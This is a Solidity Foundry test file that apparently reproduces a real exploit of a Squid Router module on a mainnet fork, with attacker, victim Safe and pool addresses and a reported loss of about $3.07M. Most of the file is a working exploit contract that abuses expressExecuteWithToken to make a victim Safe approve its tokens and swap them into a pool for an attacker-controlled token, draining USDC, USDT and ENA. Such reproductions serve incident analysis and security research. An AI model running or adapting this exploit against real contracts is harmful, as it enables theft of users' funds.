// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface ISquidRouterModule {
    enum ExecuteActionType {
        Unused0,
        Unused1,
        Swap,
        Unused3,
        Approve,
        Permit2Approve,
        WrapNative,
        Unused7
    }

    struct ExecuteAction {
        ExecuteActionType actionType;
        bytes encodedData;
    }

    struct ActionsExecutionParams {
        ExecuteAction[] actions;
        bool isStrict;
    }

    function expressExecuteWithToken(
        bytes32 commandId,
        string calldata sourceChain,
        string calldata sourceAddress,
        bytes calldata payload,
        string calldata symbol,
        uint256 amount
    ) external payable;
}

interface ISquidAttackToken is IERC20 {
    function tokens() external view returns (address[] memory);
}

// @KeyInfo - Total Lost : ~$3.07M across Ethereum and Base
// Attack Tx : https://etherscan.io/tx/0xd29d1c8d9a1b424d4e0f472bd7b4a994028d35e9737c591eae51d917543bb854
// Attacker : https://etherscan.io/address/0x9bdc730183821b6bb2b51be30b77c964fa645b91
// Exploit Contract : https://etherscan.io/address/0xe1d5fcfbba4d46f4937de369de415dd7e2d3265a
// Vulnerable Module : https://etherscan.io/address/0x1f1d37a3bf840e35c6a860c7c2da71fe555123ca
contract SquidRouterModuleTest is Test {
    bytes32 internal constant TX_HASH = 0xd29d1c8d9a1b424d4e0f472bd7b4a994028d35e9737c591eae51d917543bb854;
    uint256 internal constant FORK_BLOCK = 25_170_510;
    uint256 internal constant TX_TIMESTAMP = 1_779_690_323;

    address internal constant ATTACKER = 0x9BDC730183821b6bb2B51BE30B77C964FA645b91;
    address internal constant ORIGINAL_EXPLOIT_CONTRACT = 0xe1d5FCfBba4d46F4937de369De415dD7E2D3265a;
    address internal constant SQUID_ROUTER_MODULE = 0x1f1d37a3Bf840e35c6a860c7C2dA71Fe555123ca;
    address internal constant VICTIM_SAFE = 0xCDA714b58641a18eD69d5D1733670A5f998B2119;
    address internal constant AUTHORIZED_DELEGATE = 0x0B8B960cD7A7e0567c1b99d17fC817172ae2A261;

    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 internal constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 internal constant ENA = IERC20(0x57e114B691Db790C35207b2e685D4A43181e6061);
    IERC20 internal constant U = IERC20(0xe6Ff0FE017D09D690493deC0F0f55E8f9Cdc3512);

    address internal constant USDC_U_POOL = 0x151e90060D1c4d768f30db39b270F47df8A1fd94;
    address internal constant ENA_U_POOL = 0x2C1fb33B441d87Dd83ee0ba45fAEBa370661515F;
    address internal constant USDT_U_POOL = 0x447bed2AD8F77EDa9d308630B02635A51dA2F843;

    uint256 internal constant DRAINED_USDC = 274_731_876;
    uint256 internal constant DRAINED_USDT = 57_427_587;
    uint256 internal constant DRAINED_ENA = 12_779_619_935_370_000_000_000;

    SquidRouterModuleExploit internal exploit;

    function setUp() public {
        vm.createSelectFork("eth", FORK_BLOCK);
        vm.roll(FORK_BLOCK + 1);
        vm.warp(TX_TIMESTAMP);

        exploit = new SquidRouterModuleExploit(ATTACKER);

        vm.label(ATTACKER, "Attacker");
        vm.label(ORIGINAL_EXPLOIT_CONTRACT, "Original Exploit Contract");
        vm.label(address(exploit), "PoC Exploit Contract");
        vm.label(SQUID_ROUTER_MODULE, "SquidRouterModule");
        vm.label(VICTIM_SAFE, "Victim Safe");
        vm.label(AUTHORIZED_DELEGATE, "Authorized Delegate");
        vm.label(address(USDC), "USDC");
        vm.label(address(USDT), "USDT");
        vm.label(address(ENA), "ENA");
        vm.label(address(U), "u token");
        vm.label(USDC_U_POOL, "USDC/u Pool");
        vm.label(ENA_U_POOL, "ENA/u Pool");
        vm.label(USDT_U_POOL, "USDT/u Pool");
    }

    function testExploit() public {
        emit log_named_decimal_uint("[Begin] Victim Safe USDC", USDC.balanceOf(VICTIM_SAFE), 6);
        emit log_named_decimal_uint("[Begin] Victim Safe USDT", USDT.balanceOf(VICTIM_SAFE), 6);
        emit log_named_decimal_uint("[Begin] Victim Safe ENA", ENA.balanceOf(VICTIM_SAFE), 18);
        emit log_named_decimal_uint("[Begin] Victim Safe u", U.balanceOf(VICTIM_SAFE), 18);

        attack();

        emit log_named_decimal_uint("[End] Victim Safe USDC", USDC.balanceOf(VICTIM_SAFE), 6);
        emit log_named_decimal_uint("[End] Victim Safe USDT", USDT.balanceOf(VICTIM_SAFE), 6);
        emit log_named_decimal_uint("[End] Victim Safe ENA", ENA.balanceOf(VICTIM_SAFE), 18);
        emit log_named_decimal_uint("[End] Victim Safe u", U.balanceOf(VICTIM_SAFE), 18);
    }

    function attack() public {
        uint256 beforeSafeUsdc = USDC.balanceOf(VICTIM_SAFE);
        uint256 beforeSafeUsdt = USDT.balanceOf(VICTIM_SAFE);
        uint256 beforeSafeEna = ENA.balanceOf(VICTIM_SAFE);
        uint256 beforeSafeU = U.balanceOf(VICTIM_SAFE);
        uint256 beforePoolUsdc = USDC.balanceOf(USDC_U_POOL);
        uint256 beforePoolUsdt = USDT.balanceOf(USDT_U_POOL);
        uint256 beforePoolEna = ENA.balanceOf(ENA_U_POOL);

        vm.prank(ATTACKER, ATTACKER);
        exploit.attack(VICTIM_SAFE, AUTHORIZED_DELEGATE);

        assertEq(beforeSafeUsdc - USDC.balanceOf(VICTIM_SAFE), DRAINED_USDC, "USDC drain mismatch");
        assertEq(beforeSafeUsdt - USDT.balanceOf(VICTIM_SAFE), DRAINED_USDT, "USDT drain mismatch");
        assertEq(beforeSafeEna - ENA.balanceOf(VICTIM_SAFE), DRAINED_ENA, "ENA drain mismatch");

        assertEq(USDC.balanceOf(USDC_U_POOL) - beforePoolUsdc, DRAINED_USDC, "USDC pool receipt mismatch");
        assertEq(USDT.balanceOf(USDT_U_POOL) - beforePoolUsdt, DRAINED_USDT, "USDT pool receipt mismatch");
        assertEq(ENA.balanceOf(ENA_U_POOL) - beforePoolEna, DRAINED_ENA, "ENA pool receipt mismatch");
        assertGt(U.balanceOf(VICTIM_SAFE) - beforeSafeU, 0, "u token not received by victim safe");
    }
}

contract SquidRouterModuleExploit {
    ISquidRouterModule internal constant SQUID_ROUTER_MODULE =
        ISquidRouterModule(0x1f1d37a3Bf840e35c6a860c7C2dA71Fe555123ca);
    ISquidAttackToken internal constant U = ISquidAttackToken(0xe6Ff0FE017D09D690493deC0F0f55E8f9Cdc3512);

    address internal constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address internal constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    address internal constant UNIVERSAL_ROUTER = 0x66a9893cC07D91D95644AEDD05D03f95e1dBA8Af;
    uint24 internal constant ATTACK_POOL_FEE = 500;

    address internal immutable owner;

    constructor(address owner_) {
        owner = owner_;
    }

    function attack(address safe, address delegate) external {
        require(msg.sender == owner, "not owner");

        address[] memory tokens = U.tokens();
        for (uint256 i; i < tokens.length; ++i) {
            address token = tokens[i];
            uint256 amount = IERC20(token).balanceOf(safe);
            if (token == WETH) amount += safe.balance;
            if (amount > 10 ** 7) this.drainToken(safe, delegate, token, amount);
        }
    }

    function drainToken(address safe, address delegate, address token, uint256 amount) public {
        require(msg.sender == address(this), "only self");

        uint256 actionCount = token == WETH ? 4 : 3;
        ISquidRouterModule.ExecuteAction[] memory actions = new ISquidRouterModule.ExecuteAction[](actionCount);
        uint256 actionIndex;

        if (token == WETH) {
            actions[actionIndex++] = ISquidRouterModule.ExecuteAction({
                actionType: ISquidRouterModule.ExecuteActionType.WrapNative, encodedData: abi.encode(safe.balance)
            });
        }

        actions[actionIndex++] = ISquidRouterModule.ExecuteAction({
            actionType: ISquidRouterModule.ExecuteActionType.Approve,
            encodedData: abi.encode(token, PERMIT2, type(uint256).max)
        });
        actions[actionIndex++] = ISquidRouterModule.ExecuteAction({
            actionType: ISquidRouterModule.ExecuteActionType.Permit2Approve,
            encodedData: abi.encode(token, UNIVERSAL_ROUTER, type(uint160).max)
        });
        actions[actionIndex] = ISquidRouterModule.ExecuteAction({
            actionType: ISquidRouterModule.ExecuteActionType.Swap,
            encodedData: abi.encode(
                UNIVERSAL_ROUTER,
                amount,
                uint8(0),
                block.timestamp + 1000,
                abi.encodePacked(token, ATTACK_POOL_FEE, address(U))
            )
        });

        ISquidRouterModule.ActionsExecutionParams memory params =
            ISquidRouterModule.ActionsExecutionParams({actions: actions, isStrict: false});
        bytes memory payload = abi.encode(address(SQUID_ROUTER_MODULE), safe, delegate, params);

        SQUID_ROUTER_MODULE.expressExecuteWithToken(
            bytes32(0), "", "0xce16F69375520ab01377ce7B88f5BA8C48F8D666", payload, "WETH", 0
        );
    }
}
